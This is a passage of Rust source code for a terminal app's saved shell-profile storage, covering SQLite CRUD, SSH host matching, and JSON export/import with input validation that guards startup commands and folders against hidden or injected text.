//! Saved launch profiles (migration 23): a named shell, a working directory, an
//! optional startup command and a tab color, launched from the Terminals "+"
//! menu.
//!
//! **The shell can be an SSH host** (v1.7.0): `ssh:<host id>`. The profile then
//! connects to that host and types `cd <folder>` and the startup command once
//! the login screen is drawn, so its folder is held to a short ASCII allow-list
//! ([`ssh_folder_ok`]). Host ids are per machine, so an export carries
//! the host's address and an import matches on it ([`FileSshHost`]), never on
//! the number; a deleted host's profiles are re-pointed at [`UNMATCHED_SSH`]
//! ([`orphan_deleted_host`]) so no id can come to mean a different machine.
//!
//! **Why this is in the database and not localStorage**, where profiles lived
//! until build 69: Settings > Reset everything clears localStorage, and on
//! 2026-08-30 it took every saved profile with it. A profile is something the
//! operator typed and would miss, which makes it content, and content lives
//! here. `commands::settings::reset_app_settings` deletes a named set of
//! preference keys and never a table, and a backup is a snapshot of this file,
//! so profiles are now safe from the reset and backed up for the first time.
//!
//! **`startup_command` is executable.** It is typed into the shell when the
//! profile is launched, with no guard in between. Nothing here tries to judge
//! it, because a harmful command is shaped exactly like a useful one. What
//! keeps it honest is that every writer puts the operator in front of it: the
//! form, an import preview that shows it in full, and a restore that clears it
//! (see `db/restore.rs`). Control characters are refused
//! in every field so that nothing can hide text from that preview.
//!
//! **`wanted_shell` is a note, not a pointer.** A restore never carries a custom
//! terminal over, so the profiles that named one are re-pointed at nothing
//! ([`orphan_custom_shells`]); the name of the terminal they wanted is kept
//! there so the launcher and the edit form can say which shell to add back.
//! Nothing launches from it: a re-pointed profile opens a program only once the
//! operator has added that terminal here, in the Settings form, and picked it
//! in Edit. What the name buys is not having to work out from `Resume Git`
//! which of your shells that was.
//!
//! The id is text (a uuid the frontend makes), not an autoincrement integer,
//! because saved templates already name a profile by that string.
//!
//! **No secrets are ever stored here.**

use rusqlite::{params, Connection, OptionalExtension, Row};
use serde::{Deserialize, Serialize};

use crate::error::{AppError, AppResult};

const MAX_ID: usize = 64;
const MAX_LABEL: usize = 200;
const MAX_SHELL_ID: usize = 300;
const MAX_CWD: usize = 1024;
const MAX_STARTUP: usize = 4096;

/// The largest file an import will read. A real export of a few hundred
/// profiles is tens of kilobytes.
const MAX_FILE_BYTES: u64 = 5 * 1024 * 1024;
/// The most profiles one import may add.
const MAX_IMPORT: usize = 500;

/// The `kind` an export file carries, so a later build can add other kinds
/// (preferences) to the same format without mistaking one for the other.
pub const FILE_KIND: &str = "broadside-shell-profiles";
pub const FILE_VERSION: u32 = 1;
/// The newest version [`parse_file`] reads.
const FILE_VERSION_MAX: u32 = 2;

/// What an imported `custom:` profile points at when this machine has no custom
/// terminal of the same name. Custom terminal ids start at 1, so this never
/// names a real one, and the launcher strikes the profile through like any
/// other profile whose shell is missing.
pub const UNMATCHED_CUSTOM: &str = "custom:none";

/// What an SSH profile points at when its host is not saved here: deleted, or
/// imported from a machine whose host this one does not have. `wanted_shell`
/// then holds the host's name, for the launcher to say which. Host ids start at
/// 1, so this never names a real host.
pub const UNMATCHED_SSH: &str = "ssh:none";

/// The saved host an `ssh:<id>` shell id names, or `None` for any other shell
/// (including [`UNMATCHED_SSH`]).
pub fn ssh_host_id(shell_id: &str) -> Option<i64> {
    shell_id
        .strip_prefix("ssh:")
        .and_then(|n| n.parse::<i64>().ok())
        .filter(|n| *n > 0)
}

/// Whether this shell id points at nothing, with the name it wanted kept in
/// `wanted_shell`.
fn is_unmatched(shell_id: &str) -> bool {
    shell_id == UNMATCHED_CUSTOM || shell_id == UNMATCHED_SSH
}

/// Settings key recording that the one-time copy out of localStorage has run.
pub const KEY_LEGACY_IMPORTED: &str = "shell_profiles_legacy_imported";

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ShellProfile {
    pub id: String,
    pub label: String,
    pub shell_id: String,
    pub cwd: String,
    pub startup_command: String,
    pub color: String,
    /// The name of the custom local shell this profile asked for, and empty
    /// unless `shell_id` is [`UNMATCHED_CUSTOM`]. Written by
    /// [`orphan_custom_shells`] and by an import that could not match a name,
    /// read by the launcher and the edit form. Text for a person, never a
    /// pointer: nothing is launched from it.
    pub wanted_shell: String,
    /// Terminal background, `#rrggbb`, or empty to follow the host (an SSH
    /// profile) or the theme (migration 31). Beats the host's, as `color` does.
    pub terminal_bg: String,
    pub sort_order: i64,
    pub created_at: String,
    pub updated_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ShellProfileInput {
    pub label: String,
    pub shell_id: String,
    #[serde(default)]
    pub cwd: String,
    #[serde(default)]
    pub startup_command: String,
    #[serde(default)]
    pub color: String,
    /// Carried through a save so editing a struck-through profile's name does
    /// not lose the note. Cleared by [`normalize`] the moment the profile
    /// names a shell, so the form never has to think about it.
    #[serde(default)]
    pub wanted_shell: String,
    #[serde(default)]
    pub terminal_bg: String,
}

/// A profile to insert under an id the caller chose.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct NewShellProfile {
    pub id: String,
    #[serde(flatten)]
    pub input: ShellProfileInput,
}

/// How the one-time copy out of localStorage went.
#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct LegacyImport {
    pub imported: usize,
    /// Rows refused by validation. They stay in localStorage, which the copy
    /// never deletes.
    pub skipped: usize,
}

const SELECT_COLS: &str =
    "id, label, shell_id, cwd, startup_command, color, wanted_shell, sort_order, created_at, updated_at, terminal_bg";

fn from_row(row: &Row) -> rusqlite::Result<ShellProfile> {
    Ok(ShellProfile {
        id: row.get(0)?,
        label: row.get(1)?,
        shell_id: row.get(2)?,
        cwd: row.get(3)?,
        startup_command: row.get(4)?,
        color: row.get(5)?,
        wanted_shell: row.get(6)?,
        sort_order: row.get(7)?,
        created_at: row.get(8)?,
        updated_at: row.get(9)?,
        // Read back through the same shape the writer enforces, so a restored
        // or hand-edited row can only hand the pane a color or nothing.
        terminal_bg: row
            .get::<_, String>(10)
            .map(|c| if crate::db::hosts::is_terminal_bg(&c) { c } else { String::new() })?,
    })
}

fn validate_id(id: &str) -> AppResult<()> {
    if id.is_empty()
        || id.len() > MAX_ID
        || !id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
    {
        return Err(AppError::InvalidInput("bad profile id".into()));
    }
    Ok(())
}

fn text_field(name: &str, value: &str, max: usize) -> AppResult<()> {
    if value.chars().count() > max {
        return Err(AppError::InvalidInput(format!(
            "{name} is longer than {max} characters"
        )));
    }
    // A newline in a startup command would run a second command; an escape
    // sequence could hide text from the import preview; either in a label
    // corrupts a menu. None of them can be typed into the form. Nor can the
    // invisible marks that reorder text on screen (bidi overrides and
    // isolates), which would let an imported command read differently in the
    // preview from what is typed.
    if value.chars().any(|c| c.is_control() || is_bidi_mark(c)) {
        return Err(AppError::InvalidInput(format!(
            "{name} can't contain control characters"
        )));
    }
    Ok(())
}

fn is_bidi_mark(c: char) -> bool {
    matches!(
        c,
        '\u{061C}' | '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
    )
}

/// The punctuation an SSH profile's folder may hold, besides ASCII letters and
/// digits.
///
/// The folder is typed into the host's login shell as `cd '<folder>'`, and the
/// keystrokes are read by the remote line editor before any shell sees the
/// quotes. So quoting is not what keeps a folder a folder: a control character
/// (Ctrl-U, Enter) rewrites or runs the line, fish reads `\'` inside single
/// quotes, cmd.exe (Windows OpenSSH) ignores them and acts on `&` and `|`,
/// PowerShell ends a single-quoted string at any of U+2018..U+201B, and bash 4
/// in a C locale reads every non-ASCII byte as an editing key. An allow-list
/// of plain ASCII is the one rule that holds on all of them; a folder outside
/// it can still be reached with a `cd` in the startup command, which the
/// operator types and reads. The frontend has the same set
/// (src/lib/sshStartupLine.ts) and refuses to type any other folder.
const SSH_FOLDER_PUNCT: &str = " ._-~/+,@:=#()[]";

fn ssh_folder_char_ok(c: char) -> bool {
    c.is_ascii_alphanumeric() || SSH_FOLDER_PUNCT.contains(c)
}

/// Whether `folder` may be an SSH profile's: every character is on the
/// allow-list above. Also the check a backup restore re-runs on every SSH
/// profile it brings in (see `db/restore.rs`), because a restore copies rows
/// without [`normalize`].
pub(crate) fn ssh_folder_ok(folder: &str) -> bool {
    folder.chars().all(ssh_folder_char_ok)
}

/// The refusal for a folder [`ssh_folder_ok`] turns down, naming what it holds
/// that is not allowed: a character as itself when that reads unambiguously,
/// otherwise as its code point (a curly quote, a no-break space).
fn ssh_folder_refusal(folder: &str) -> String {
    const MAX_NAMED: usize = 10;
    let mut bad: Vec<char> = Vec::new();
    for c in folder.chars().filter(|&c| !ssh_folder_char_ok(c)) {
        if !bad.contains(&c) {
            bad.push(c);
        }
    }
    let named = bad
        .iter()
        .take(MAX_NAMED)
        .map(|&c| {
            if c.is_alphanumeric() || c.is_ascii_punctuation() {
                c.to_string()
            } else {
                format!("U+{:04X}", c as u32)
            }
        })
        .collect::<Vec<_>>()
        .join(" ");
    let more = if bad.len() > MAX_NAMED { " and more" } else { "" };
    let allowed = SSH_FOLDER_PUNCT
        .trim()
        .chars()
        .map(String::from)
        .collect::<Vec<_>>()
        .join(" ");
    format!(
        "an SSH profile's folder can't contain {named}{more}: only letters A-Z, digits, spaces and {allowed}"
    )
}

/// Checks and trims a profile. Enforced on every write, including both kinds of
/// import, so a stored row is always one the form could have produced.
fn normalize(input: &ShellProfileInput) -> AppResult<ShellProfileInput> {
    let mut out = ShellProfileInput {
        label: input.label.trim().to_string(),
        shell_id: input.shell_id.trim().to_string(),
        cwd: input.cwd.trim().to_string(),
        startup_command: input.startup_command.trim().to_string(),
        color: input.color.trim().to_string(),
        wanted_shell: input.wanted_shell.trim().to_string(),
        terminal_bg: input.terminal_bg.trim().to_ascii_lowercase(),
    };
    if out.label.is_empty() {
        return Err(AppError::InvalidInput("name is required".into()));
    }
    if out.shell_id.is_empty() {
        return Err(AppError::InvalidInput("shell is required".into()));
    }
    text_field("name", &out.label, MAX_LABEL)?;
    text_field("shell", &out.shell_id, MAX_SHELL_ID)?;
    text_field("working directory", &out.cwd, MAX_CWD)?;
    text_field("startup command", &out.startup_command, MAX_STARTUP)?;
    text_field("custom shell name", &out.wanted_shell, MAX_LABEL)?;
    // An SSH shell is a host id or the "no host" marker, nothing in between:
    // `ssh:web-01` or `ssh:0` would be a shell id no launcher can resolve and
    // no reader of this table should have to guess about.
    if out.shell_id.starts_with("ssh:")
        && out.shell_id != UNMATCHED_SSH
        && ssh_host_id(&out.shell_id).is_none()
    {
        return Err(AppError::InvalidInput("bad SSH host in shell".into()));
    }
    if out.shell_id.starts_with("ssh:") && !ssh_folder_ok(&out.cwd) {
        return Err(AppError::InvalidInput(ssh_folder_refusal(&out.cwd)));
    }
    // The note only means something while there is nothing to point at, so a
    // profile that names a shell cannot carry one. That keeps a single rule
    // ("a name here means the shell is missing") true for every reader, and
    // means no writer has to remember to clear it.
    if !is_unmatched(&out.shell_id) {
        out.wanted_shell.clear();
    }
    let color_ok = out.color.is_empty()
        || (out.color.len() == 7
            && out.color.starts_with('#')
            && out.color[1..].chars().all(|c| c.is_ascii_hexdigit()));
    if !color_ok {
        return Err(AppError::InvalidInput(
            "color must be empty or #rrggbb".into(),
        ));
    }
    if !out.terminal_bg.is_empty() && !crate::db::hosts::is_terminal_bg(&out.terminal_bg) {
        return Err(AppError::InvalidInput(
            "terminal background must be empty or #rrggbb".into(),
        ));
    }
    Ok(out)
}

pub fn list(conn: &Connection) -> AppResult<Vec<ShellProfile>> {
    let sql = format!(
        "SELECT {SELECT_COLS} FROM shell_profiles
          ORDER BY sort_order ASC, created_at ASC, id ASC"
    );
    let mut stmt = conn.prepare(&sql)?;
    let rows = stmt.query_map([], from_row)?;
    let mut out = Vec::new();
    for r in rows {
        out.push(r?);
    }
    Ok(out)
}

pub fn get(conn: &Connection, id: &str) -> AppResult<ShellProfile> {
    let sql = format!("SELECT {SELECT_COLS} FROM shell_profiles WHERE id = ?1");
    let mut stmt = conn.prepare(&sql)?;
    stmt.query_row(params![id], from_row)
        .optional()?
        .ok_or_else(|| AppError::InvalidInput("that profile no longer exists".into()))
}

fn insert_row(
    conn: &Connection,
    id: &str,
    input: &ShellProfileInput,
    sort_order: i64,
    now: &str,
) -> AppResult<()> {
    conn.execute(
        "INSERT INTO shell_profiles
             (id, label, shell_id, cwd, startup_command, color, wanted_shell,
              sort_order, created_at, updated_at, terminal_bg)
         VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?9, ?10)",
        params![
            id,
            input.label,
            input.shell_id,
            input.cwd,
            input.startup_command,
            input.color,
            input.wanted_shell,
            sort_order,
            now,
            input.terminal_bg
        ],
    )?;
    Ok(())
}

fn next_sort_order(conn: &Connection) -> AppResult<i64> {
    Ok(conn.query_row(
        "SELECT COALESCE(MAX(sort_order) + 1, 0) FROM shell_profiles",
        [],
        |r| r.get(0),
    )?)
}

/// Creates a profile. With `after`, it goes directly below that profile (a
/// duplicate turns up where the operator was looking); otherwise at the end.
pub fn create(
    conn: &Connection,
    id: &str,
    input: &ShellProfileInput,
    after: Option<&str>,
) -> AppResult<ShellProfile> {
    validate_id(id)?;
    let input = normalize(input)?;
    let now = crate::clock::now_rfc3339();
    let tx = conn.unchecked_transaction()?;
    let anchor: Option<i64> = match after {
        Some(a) => tx
            .query_row(
                "SELECT sort_order FROM shell_profiles WHERE id = ?1",
                params![a],
                |r| r.get(0),
            )
            .optional()?,
        None => None,
    };
    let position = match anchor {
        Some(order) => {
            tx.execute(
                "UPDATE shell_profiles SET sort_order = sort_order + 1 WHERE sort_order > ?1",
                params![order],
            )?;
            order + 1
        }
        None => next_sort_order(&tx)?,
    };
    insert_row(&tx, id, &input, position, &now)?;
    tx.commit()?;
    get(conn, id)
}

pub fn update(conn: &Connection, id: &str, input: &ShellProfileInput) -> AppResult<ShellProfile> {
    let input = normalize(input)?;
    let now = crate::clock::now_rfc3339();
    let changed = conn.execute(
        "UPDATE shell_profiles
            SET label = ?1, shell_id = ?2, cwd = ?3, startup_command = ?4, color = ?5,
                wanted_shell = ?6, updated_at = ?7, terminal_bg = ?9
          WHERE id = ?8",
        params![
            input.label,
            input.shell_id,
            input.cwd,
            input.startup_command,
            input.color,
            input.wanted_shell,
            now,
            id,
            input.terminal_bg
        ],
    )?;
    if changed == 0 {
        return Err(AppError::InvalidInput("that profile no longer exists".into()));
    }
    get(conn, id)
}

pub fn delete(conn: &Connection, id: &str) -> AppResult<usize> {
    Ok(conn.execute("DELETE FROM shell_profiles WHERE id = ?1", params![id])?)
}

/// Points every profile in `conn` that names a custom terminal at
/// [`UNMATCHED_CUSTOM`], noting the name `names_from` gives the terminal it was
/// pointing at, and says how many were changed.
///
/// For the restore (`db/restore.rs`), which never carries custom terminals
/// over: `conn` is the live database mid-import and `names_from` the staged
/// copy of the file, the only place the names still exist. A dangling
/// `custom:<id>` cannot be left behind, because it would open whichever of this
/// machine's own entries has that number.
///
/// The note exists because "pick this profile's shell again" is a poor
/// instruction when the profile is the only record of which shell that was.
/// `Resume Git` is a guessable name and `Financial Dashboard Dev` is not.
///
/// Three statements, in this order, so that one rule holds afterwards however
/// odd the database was on the way in: a name here means the shell is missing.
/// Every note goes first, including any the file arrived with, because the only
/// name this build trusts is one it read off the terminal a profile actually
/// named. Then the names it could read, then the re-pointing. Opens no
/// transaction of its own: the restore runs it inside the import's.
pub fn orphan_custom_shells(conn: &Connection, names_from: &Connection) -> AppResult<usize> {
    let named = wanted_names(names_from);
    conn.execute(
        "UPDATE shell_profiles SET wanted_shell = '' WHERE wanted_shell <> ''",
        [],
    )?;
    for (id, label) in &named {
        conn.execute(
            "UPDATE shell_profiles SET wanted_shell = ?1 WHERE id = ?2",
            params![label, id],
        )?;
    }
    let changed = conn.execute(
        "UPDATE shell_profiles SET shell_id = ?1          WHERE shell_id LIKE 'custom:%' AND shell_id <> ?1",
        params![UNMATCHED_CUSTOM],
    )?;
    Ok(changed)
}

/// Each profile that names a custom terminal, paired with that terminal's name.
///
/// Best effort on purpose. The names are read out of a staged copy of a file
/// somebody else may have made, so each one is held to what the form would
/// accept and
/// dropped if it is not (a name is shown in a menu, and an escape sequence in
/// one could hide the rest of the row). A profile whose terminal cannot be
/// found, or a `custom_terminals` table not shaped the way this build writes
/// it, gives no name rather than an error: the re-pointing that follows is the
/// security-carrying half and must happen whatever shape the file is in.
fn wanted_names(conn: &Connection) -> Vec<(String, String)> {
    let read = || -> AppResult<Vec<(String, String)>> {
        let mut stmt = conn.prepare(
            "SELECT p.id, COALESCE(t.label, '')
               FROM shell_profiles p
               LEFT JOIN custom_terminals t
                      ON t.id = CAST(SUBSTR(p.shell_id, 8) AS INTEGER)
              WHERE p.shell_id LIKE 'custom:%' AND p.shell_id <> ?1",
        )?;
        let rows = stmt.query_map(params![UNMATCHED_CUSTOM], |r| {
            Ok((r.get::<_, String>(0)?, r.get::<_, String>(1)?))
        })?;
        Ok(rows.collect::<Result<Vec<_>, _>>()?)
    };
    read()
        .unwrap_or_default()
        .into_iter()
        .map(|(id, label)| {
            let label = label.trim().to_string();
            let usable = text_field("custom shell name", &label, MAX_LABEL).is_ok();
            (id, if usable { label } else { String::new() })
        })
        .collect()
}

/// Points the profiles that open host `host_id` at [`UNMATCHED_SSH`], noting
/// `label` as the host they wanted, and says how many. For the host delete,
/// inside its transaction.
///
/// Host ids are never reused (the table is AUTOINCREMENT), so a dangling
/// `ssh:<id>` would not open a stranger's machine today. It is re-pointed
/// anyway, because "this id can never mean another host" is a property of
/// someone else's schema, and a profile types a command into whatever it opens.
/// The name is what lets the launcher say which host to add back.
pub fn orphan_deleted_host(conn: &Connection, host_id: i64, label: &str) -> AppResult<usize> {
    let label = label.trim();
    let note = if text_field("host name", label, MAX_LABEL).is_ok() {
        label
    } else {
        ""
    };
    Ok(conn.execute(
        "UPDATE shell_profiles SET shell_id = ?1, wanted_shell = ?2 WHERE shell_id = ?3",
        params![UNMATCHED_SSH, note, format!("ssh:{host_id}")],
    )?)
}

/// Points every SSH profile whose host is not in `hosts` at [`UNMATCHED_SSH`],
/// and says how many. For the restore and for deleting every host: either can
/// leave `ssh:<id>` naming a row that is no longer there, and after a restore
/// the id sequence is this machine's, not the file's, so a later host could be
/// given that number.
pub fn orphan_dangling_ssh(conn: &Connection) -> AppResult<usize> {
    Ok(conn.execute(
        "UPDATE shell_profiles SET shell_id = ?1, wanted_shell = ''
          WHERE shell_id LIKE 'ssh:%' AND shell_id <> ?1
            AND NOT EXISTS (
                SELECT 1 FROM hosts h
                 WHERE 'ssh:' || h.id = shell_profiles.shell_id)",
        params![UNMATCHED_SSH],
    )?)
}

/// Empties the folder of every SSH profile whose folder fails
/// [`ssh_folder_ok`], and says how many. For the restore, which copies rows
/// without [`normalize`]: the folder is typed into the host's shell, so a row
/// that never met the allow-list must not keep one. `LIKE` matches `SSH:`
/// too, which is the safe side of the frontend's own test.
pub fn clear_unsafe_ssh_folders(conn: &Connection) -> AppResult<usize> {
    let mut stmt = conn.prepare(
        "SELECT rowid, cwd FROM shell_profiles WHERE shell_id LIKE 'ssh:%' AND cwd <> ''",
    )?;
    let bad: Vec<i64> = stmt
        .query_map([], |r| Ok((r.get::<_, i64>(0)?, r.get::<_, String>(1)?)))?
        .collect::<Result<Vec<_>, _>>()?
        .into_iter()
        .filter(|(_, cwd)| !ssh_folder_ok(cwd))
        .map(|(rowid, _)| rowid)
        .collect();
    for rowid in &bad {
        conn.execute("UPDATE shell_profiles SET cwd = '' WHERE rowid = ?1", [rowid])?;
    }
    Ok(bad.len())
}

/// Rewrites the order: `ids` first, in the order given, then any profile the
/// list did not mention, in its existing order. Tolerant of a stale list (a
/// profile deleted or added elsewhere in the meantime) rather than refusing the
/// drag the operator just made. Dense integers from 0.
pub fn reorder(conn: &Connection, ids: &[String]) -> AppResult<()> {
    let tx = conn.unchecked_transaction()?;
    let current: Vec<String> = list(&tx)?.into_iter().map(|p| p.id).collect();
    let mut order: Vec<&String> = Vec::with_capacity(current.len());
    for id in ids {
        if current.contains(id) && !order.contains(&id) {
            order.push(id);
        }
    }
    for id in &current {
        if !order.contains(&id) {
            order.push(id);
        }
    }
    for (i, id) in order.iter().enumerate() {
        tx.execute(
            "UPDATE shell_profiles SET sort_order = ?1 WHERE id = ?2",
            params![i as i64, id],
        )?;
    }
    tx.commit()?;
    Ok(())
}

/// The one-time copy of the profiles build 68 and earlier kept in localStorage.
///
/// Runs at most once per database: it records [`KEY_LEGACY_IMPORTED`], and it
/// does nothing if the table already holds anything, so a second window, a
/// reload or a stale copy of localStorage can never duplicate the list. Ids and
/// order are kept, because saved templates name a profile by its id. A row that
/// fails validation is skipped and counted rather than failing the rest: the
/// localStorage value is never deleted, so a skipped row is not lost.
pub fn import_legacy(conn: &Connection, rows: &[NewShellProfile]) -> AppResult<LegacyImport> {
    let tx = conn.unchecked_transaction()?;
    let done = crate::db::settings::get_bool(&tx, KEY_LEGACY_IMPORTED, false)?;
    let existing: i64 = tx.query_row("SELECT COUNT(*) FROM shell_profiles", [], |r| r.get(0))?;
    let mut result = LegacyImport { imported: 0, skipped: 0 };
    if !done && existing == 0 {
        let now = crate::clock::now_rfc3339();
        let mut order = 0i64;
        for row in rows {
            let ok = validate_id(&row.id).and_then(|_| normalize(&row.input));
            let taken = tx
                .query_row(
                    "SELECT 1 FROM shell_profiles WHERE id = ?1",
                    params![row.id],
                    |_| Ok(()),
                )
                .optional()?
                .is_some();
            match ok {
                Ok(input) if !taken => {
                    insert_row(&tx, &row.id, &input, order, &now)?;
                    order += 1;
                    result.imported += 1;
                }
                _ => result.skipped += 1,
            }
        }
    }
    crate::db::settings::set(&tx, KEY_LEGACY_IMPORTED, "true")?;
    tx.commit()?;
    Ok(result)
}

/// Adds profiles from an import, after the ones already saved, in the order
/// given. All or nothing: every row is checked before any is written.
pub fn import_many(conn: &Connection, rows: &[NewShellProfile]) -> AppResult<usize> {
    if rows.len() > MAX_IMPORT {
        return Err(AppError::InvalidInput(format!(
            "an import can add at most {MAX_IMPORT} profiles"
        )));
    }
    let mut checked = Vec::with_capacity(rows.len());
    for row in rows {
        validate_id(&row.id)?;
        checked.push((row.id.as_str(), normalize(&row.input)?));
    }
    let now = crate::clock::now_rfc3339();
    let tx = conn.unchecked_transaction()?;
    let mut order = next_sort_order(&tx)?;
    for (id, input) in &checked {
        insert_row(&tx, id, input, order, &now)?;
        order += 1;
    }
    tx.commit()?;
    Ok(checked.len())
}

// --- Export and import files -------------------------------------------------

#[derive(Debug, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct ProfileFile {
    kind: String,
    version: u32,
    profiles: Vec<FileProfile>,
}

/// One profile as it travels. No id and no timestamps: an import always makes
/// new rows, and the order is the array's.
#[derive(Debug, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct FileProfile {
    label: String,
    shell_id: String,
    #[serde(default)]
    cwd: String,
    #[serde(default)]
    startup_command: String,
    #[serde(default)]
    color: String,
    /// Absent from files written before 1.9.0, which import as "follow".
    #[serde(default, skip_serializing_if = "String::is_empty")]
    terminal_bg: String,
    /// For a `custom:<id>` shell, that custom terminal's name. Ids are per
    /// machine, so an import matches by this name instead, and never trusts the
    /// number: id 1 on the other machine is whatever id 1 is here.
    ///
    /// A profile that already points at no shell exports the name it is still
    /// asking for, so a profile orphaned by a restore can be carried to a
    /// machine that has the shell and land on it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    custom_terminal: Option<String>,
    /// For an SSH profile, the host it opens. Host ids are per machine, so an
    /// import matches on the address (then the name) instead, and the number
    /// in `shell_id` is never read.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    ssh_host: Option<FileSshHost>,
}

/// The host an SSH profile opens, as an export carries it. Never a credential:
/// the address and the name, which is what the Hosts list already shows.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct FileSshHost {
    #[serde(default)]
    label: String,
    #[serde(default)]
    hostname: String,
    #[serde(default)]
    port: u16,
    #[serde(default)]
    username: String,
}

/// The version a file is written as. A file holding an SSH profile is version
/// 2, so a build from before SSH profiles refuses it ("made by a newer
/// Broadside") rather than storing `ssh:<id>` as it stands, which a later
/// upgrade would then open as whatever host has that number here. A file
/// without one stays version 1 and imports into any build, as before.
const FILE_VERSION_SSH: u32 = 2;

/// Profiles as an export file, in launcher order, and how many there are. The
/// caller writes it, outside the database lock.
///
/// `ids` picks a subset (the Hosts tab exports one profile, or the ones
/// ticked); `None` is every profile, which is what the launcher's Export does.
/// The order is always the launcher's, never the order the ids were given in:
/// an export file is a list of profiles, and the list has an order already.
///
/// A subset that matches nothing is an error rather than an empty file, since
/// the only way to ask for one is to tick profiles that have since gone.
pub fn export_json(conn: &Connection, ids: Option<&[String]>) -> AppResult<(String, usize)> {
    let mut profiles = list(conn)?;
    if let Some(ids) = ids {
        profiles.retain(|p| ids.contains(&p.id));
        if profiles.is_empty() {
            return Err(AppError::InvalidInput(
                "those profiles are no longer saved".into(),
            ));
        }
    }
    let customs = crate::db::custom_terminals::list(conn)?;
    let hosts = crate::db::hosts::list_all(conn)?;
    let has_ssh = profiles.iter().any(|p| p.shell_id.starts_with("ssh:"));
    let file = ProfileFile {
        kind: FILE_KIND.into(),
        version: if has_ssh { FILE_VERSION_SSH } else { FILE_VERSION },
        profiles: profiles
            .iter()
            .map(|p| FileProfile {
                ssh_host: if p.shell_id.starts_with("ssh:") {
                    Some(
                        ssh_host_id(&p.shell_id)
                            .and_then(|id| hosts.iter().find(|h| h.id == id))
                            .map(|h| FileSshHost {
                                label: h.label.clone(),
                                hostname: h.hostname.clone(),
                                port: h.port,
                                username: h.username.clone(),
                            })
                            // A profile whose host is gone exports the name it
                            // is still asking for, like an orphaned custom one.
                            .unwrap_or_else(|| FileSshHost {
                                label: p.wanted_shell.clone(),
                                hostname: String::new(),
                                port: 0,
                                username: String::new(),
                            }),
                    )
                } else {
                    None
                },
                label: p.label.clone(),
                shell_id: p.shell_id.clone(),
                cwd: p.cwd.clone(),
                startup_command: p.startup_command.clone(),
                color: p.color.clone(),
                terminal_bg: p.terminal_bg.clone(),
                custom_terminal: p
                    .shell_id
                    .strip_prefix("custom:")
                    .and_then(|raw| raw.parse::<i64>().ok())
                    .and_then(|id| customs.iter().find(|t| t.id == id))
                    .map(|t| t.label.clone())
                    .or_else(|| {
                        Some(p.wanted_shell.clone())
                            .filter(|w| !w.is_empty() && p.shell_id.starts_with("custom:"))
                    }),
            })
            .collect(),
    };
    Ok((serde_json::to_string_pretty(&file)?, profiles.len()))
}

/// What an imported SSH profile calls its host when nothing here matches: the
/// name it had, or its address when it had none.
fn ssh_host_name(h: &FileSshHost) -> String {
    let label = h.label.trim();
    if !label.is_empty() {
        return label.to_string();
    }
    match (h.username.trim(), h.hostname.trim()) {
        (_, "") => String::new(),
        ("", host) => host.to_string(),
        (user, host) => format!("{user}@{host}"),
    }
}

/// This machine's saved host for an imported SSH profile: the one at the same
/// address (user, host name and port) if there is one, else the only one with
/// the same name. A name two hosts share matches neither, because picking one
/// of them would be a guess about which machine a startup command is typed on.
fn matching_host(hosts: &[crate::db::hosts::Host], want: &FileSshHost) -> Option<i64> {
    let hostname = want.hostname.trim();
    if !hostname.is_empty() {
        let at = hosts.iter().find(|h| {
            h.hostname.trim().eq_ignore_ascii_case(hostname)
                && h.port == want.port
                && h.username.trim() == want.username.trim()
        });
        if let Some(h) = at {
            return Some(h.id);
        }
    }
    let label = want.label.trim();
    if label.is_empty() {
        return None;
    }
    let mut named = hosts
        .iter()
        .filter(|h| h.label.trim().eq_ignore_ascii_case(label));
    match (named.next(), named.next()) {
        (Some(h), None) => Some(h.id),
        _ => None,
    }
}

/// Reads an import file's text, refusing anything too large to be an export.
/// Needs no database, so the command runs it before taking the lock.
pub fn read_file_text(path: &str) -> AppResult<String> {
    let size = std::fs::metadata(path)
        .map_err(|e| AppError::InvalidInput(format!("could not read the file: {e}")))?
        .len();
    if size > MAX_FILE_BYTES {
        return Err(AppError::InvalidInput(
            "this file is too large to be a profile export".into(),
        ));
    }
    std::fs::read_to_string(path)
        .map_err(|e| AppError::InvalidInput(format!("could not read the file: {e}")))
}

/// Parses an export file for the import preview. Writes nothing.
///
/// The whole file is refused if any profile in it is invalid, naming which one,
/// the way a broken skill file is: a half-imported list is harder to reason
/// about than a clear "fix profile 3". A `custom:` shell is re-pointed at this
/// machine's custom terminal of the same name, or at [`UNMATCHED_CUSTOM`] while
/// keeping the name it wanted, so the preview and the launcher can say which
/// shell to add rather than only that one is missing.
pub fn parse_file(conn: &Connection, text: &str) -> AppResult<Vec<ShellProfileInput>> {
    let file: ProfileFile = serde_json::from_str(text).map_err(|_| {
        AppError::InvalidInput("this isn't a Broadside shell profile file".into())
    })?;
    if file.kind != FILE_KIND {
        return Err(AppError::InvalidInput(
            "this isn't a Broadside shell profile file".into(),
        ));
    }
    if file.version > FILE_VERSION_MAX {
        return Err(AppError::InvalidInput(format!(
            "this profile file is version {}, and this build reads up to version {FILE_VERSION_MAX}: it was made by a newer Broadside, so update this one to import it",
            file.version
        )));
    }
    if file.profiles.len() > MAX_IMPORT {
        return Err(AppError::InvalidInput(format!(
            "this file holds {} profiles, and an import can add at most {MAX_IMPORT}",
            file.profiles.len()
        )));
    }
    let customs = crate::db::custom_terminals::list(conn)?;
    let hosts = crate::db::hosts::list_all(conn)?;
    let mut out = Vec::with_capacity(file.profiles.len());
    for (i, p) in file.profiles.into_iter().enumerate() {
        let is_ssh = p.shell_id.trim().starts_with("ssh:");
        let wanted = if is_ssh {
            p.ssh_host
                .as_ref()
                .map(ssh_host_name)
                .unwrap_or_default()
        } else {
            p.custom_terminal.clone().unwrap_or_default()
        };
        let shell_id = if is_ssh {
